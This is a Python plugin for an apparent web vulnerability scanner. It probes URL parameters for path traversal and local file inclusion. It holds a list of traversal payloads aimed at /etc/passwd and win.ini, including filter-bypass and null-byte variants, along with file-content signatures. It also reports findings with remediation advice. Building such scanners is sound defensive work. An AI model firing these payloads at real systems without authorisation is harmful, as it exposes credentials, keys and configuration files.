"""Path traversal / local file inclusion probe."""

from __future__ import annotations

from core import response_diff
from core.poc_api import PocContext, PocPlugin, Status
from core.plugin_api import Severity
from core.poc_util import slug

SIGNATURES = ("root:x:0:0", "[extensions]", "[boot loader]", "daemon:x:")
PAYLOADS = ("../../../../etc/passwd", "../../../../windows/win.ini",
            "....//....//....//etc/passwd", "../../../../etc/passwd%00")


class Lfi(PocPlugin):
    id = "poc.lfi"
    name = "Path traversal / LFI"
    description = "Requests traversal payloads and looks for well-known file contents."
    version = "1.1.0"
    order = 60
    needs = ("params",)

    def run(self, ctx: PocContext) -> None:
        soft = ctx.soft()
        for url, param in ctx.pick("lfi", limit=8):
            baseline = ctx.get(ctx.url_with(url, param, "readme.txt"))
            for payload in PAYLOADS:
                target = ctx.url_with(url, param, payload)
                res = ctx.get(target)
                if res is None or res.status >= 400:
                    continue
                hit = next((sig for sig in SIGNATURES if sig in res.text), "")
                if not hit:
                    continue
                diff = response_diff.compare(baseline, res, soft)
                if diff.soft:
                    continue
                ctx.emit(
                    title=f"Path traversal in '{param}'",
                    severity=Severity.HIGH, status=Status.CONFIRMED,
                    confidence="high" if diff.interesting else "medium",
                    category="poc.lfi", url=target, param=param,
                    evidence=ctx.evidence_block(res, res),
                    description=f"Payload `{payload}` returned local file content "
                                f"(signature `{hit}`). {diff.describe()}.",
                    impact="Read arbitrary files readable by the web user: "
                           "configuration, keys, /etc/passwd, source code.",
                    remediation="Resolve the path with realpath and verify it "
                                "stays inside the allowed base directory.",
                    cwe="CWE-22", owasp="A01:2021", tags=["lfi", "traversal"],
                    artifacts=[ctx.artifact(f"{slug(param)}-lfi.sh",
                                            ctx.curl("GET", target) + "\n", True)])
                break
